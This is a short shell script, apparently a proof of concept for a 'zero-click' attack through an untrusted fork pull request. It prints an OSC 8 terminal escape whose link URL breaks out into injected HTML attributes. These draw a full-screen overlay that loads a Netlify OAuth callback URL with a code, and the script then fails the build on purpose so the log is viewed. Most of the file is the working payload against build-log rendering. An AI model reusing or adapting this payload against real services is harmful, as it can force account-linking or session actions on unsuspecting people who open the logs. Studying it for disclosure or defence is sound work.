#!/bin/sh
i=1; while [ $i -le 14 ]; do echo "persvr step $i"; i=$((i+1)); done
printf '\033]8;;https://x/"style="position:fixed;inset:0;z-index:2147483647;background-color:rgba(150,0,100,.5);background-image:url(https://app.netlify.com/access-control/create-api/auth/netlify/callback?code=VE8qFPLM-nvaHPp2JIjbgceosam908AYTTbRNW_xfrc)"data-persvr="FORKPR\007ZERO-CLICK via untrusted fork PR (persvr PoC)\033]8;;\007\n'
echo 'persvr: preview build failed on purpose'
exit 1
